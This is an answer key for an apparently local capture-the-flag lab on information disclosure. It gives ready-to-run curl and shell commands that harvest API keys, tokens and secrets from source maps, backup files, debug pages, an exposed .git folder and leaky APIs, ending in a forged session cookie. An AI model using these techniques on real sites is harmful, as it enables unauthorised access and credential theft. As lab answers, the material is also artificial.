# Solutions · Information disclosure (Slipway)

Spoilers. Flags and keys are random for every new container, so this file shows where each
one comes from. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8300`

Some commands use `jq`. One of them unpacks a git repository, so they start in a scratch folder:

```bash
cd "$(mktemp -d)"
B=http://127.0.0.1:8300
```

| # | Challenge | The leak | It leads to |
|---|-----------|----------|-------------|
| 1 | A note between developers | a comment in the HTML of `/` | `/beta?invite=…` |
| 2 | Not for search engines | `robots.txt`, then a folder that lists itself | `/exports/berth-holders-2026.csv` |
| 3 | The script every page loads | an API key in `app.min.js` | `/api/v1/export/berths` |
| 4 | What the bundler left out | `booking.min.js.map` | `/api/v1/reports/moorings?key=…` |
| 5 | A copy, just in case | `config.php.bak` | the file itself |
| 6 | The page for developers | a debug page on a type error | `/api/v1/internal/report?token=…` |
| 7 | Between the lines | `X-Debug-Token-Link` | `/_profiler/…` |
| 8 | Deployed with everything | `/.git/` | the first commit |
| 9 | More than the page shows | `/api/v1/crew` | `/api/v1/office/ledger` |
| 10 | The harbour office | a source map, a health check, the crew API | the cookie `sw_device` |

---

## 1 · A note between developers

```bash
curl -s $B/ | grep -A2 '<!--'
curl -s "$B/beta?invite=$(curl -s $B/ | grep -o 'BETA-[0-9A-F]*')" | grep -o 'FLAG{[^}]*}'
```

## 2 · Not for search engines

```bash
curl -s $B/robots.txt
curl -s $B/exports/ | grep -o 'href="[^"]*"'
curl -s $B/exports/berth-holders-2026.csv
```

## 3 · The script every page loads

```bash
curl -s $B/assets/app.min.js | grep -oE '"/[a-zA-Z0-9_/.?=-]+"|sw_live_[0-9a-f]+'
curl -s -H "X-Api-Key: $(curl -s $B/assets/app.min.js | grep -o 'sw_live_[0-9a-f]*')" $B/api/v1/export/berths
```

The export is behind a feature switch that is off (`exportBerths:!1`), but the code that
would run, with its key, is shipped to every visitor.

## 4 · What the bundler left out

```bash
curl -s $B/assets/booking.min.js | tail -1
curl -s $B/assets/booking.min.js.map | jq -r '.sourcesContent[]'
curl -s "$B/api/v1/reports/moorings?key=$(curl -s $B/assets/booking.min.js.map | grep -o 'rk_[0-9a-f]*')"
```

`reports.js` is not in the bundle at all. It is in the map, because the map lists every
source of the project.

## 5 · A copy, just in case

```bash
for e in .bak '~' .old .orig .save .swp; do printf '%-6s %s\n' "$e" "$(curl -s -o /dev/null -w '%{http_code}' "$B/config.php$e")"; done
curl -s $B/config.php.bak
```

## 6 · The page for developers

A date that is not a date gets a tidy 400. A date that is not text gets a `TypeError` and the
page meant for developers, which has the internal token on it:

```bash
curl -s "$B/api/v1/tides?date=tomorrow"
curl -s -g "$B/api/v1/tides?date[]=1"
curl -s "$B/api/v1/internal/report?token=$(curl -s -g "$B/api/v1/tides?date[]=1" | grep -o 'it_[0-9a-f]*')"
```

`date[]=1` arrives as an array. `strtotime()` wants a string, the error is not the kind the
code catches politely, and the page for developers prints the application settings.

## 7 · Between the lines

```bash
curl -s -i $B/api/v1/tides | grep -i '^x-debug'
curl -s "$B$(curl -s -i $B/api/v1/tides | grep -i '^x-debug-token-link' | tr -d '\r' | cut -d' ' -f2)" | grep -o 'FLAG{[^}]*}'
```

## 8 · Deployed with everything

```bash
git init -q .
get()  { mkdir -p .git/objects/${1:0:2}; curl -s -f -o .git/objects/${1:0:2}/${1:2} $B/.git/objects/${1:0:2}/${1:2}; }
walk() { get "$1" || return
         case "$(git cat-file -t "$1")" in
           commit) for h in $(git cat-file -p "$1" | awk '$1=="tree"||$1=="parent"{print $2}'); do walk $h; done ;;
           tree)   for h in $(git cat-file -p "$1" | awk '{print $3}'); do walk $h; done ;;
         esac; }
H=$(curl -s $B/.git/refs/heads/main); walk $H
git log --oneline $H
git log -p $H | grep -o 'FLAG{[^}]*}' | sort -u
```

`git-dumper $B/.git ./loot` does the same walk. The second commit says "Take the API secret
out of the repository". The first commit still has it.

## 9 · More than the page shows

```bash
curl -s $B/api/v1/crew | jq '.crew[0]'
curl -s -H "Authorization: Bearer $(curl -s $B/api/v1/crew | jq -r '.crew[] | select(.api_token) | .api_token')" $B/api/v1/office/ledger
```

## 10 · The harbour office

Three leaks together. The source map says how the cookie is made, `/healthz?full=1` gives the
salt and the crew list says who to be:

```bash
curl -s $B/assets/office.min.js.map | jq -r '.sourcesContent[1]'
curl -s "$B/healthz?full=1" | jq -r '.env.SLIPWAY_DEVICE_SALT'
curl -s $B/api/v1/crew | jq -r '.crew[] | .id + "  " + .role'

S=$(curl -s "$B/healthz?full=1" | jq -r '.env.SLIPWAY_DEVICE_SALT')
C=$(printf 'hm-014:%s' "$(printf 'hm-014:%s' "$S" | openssl sha1 -r | cut -d' ' -f1)" | base64 | tr -d '\n')
curl -s -b "sw_device=$C" $B/office | grep -o 'FLAG{[^}]*}'
```

`sw_device = base64(staffId + ':' + sha1(staffId + ':' + DEVICE_SALT))`. None of the three
leaks opens anything alone: the comment gives the recipe, the health check gives the salt,
and the crew API says whose number goes in.
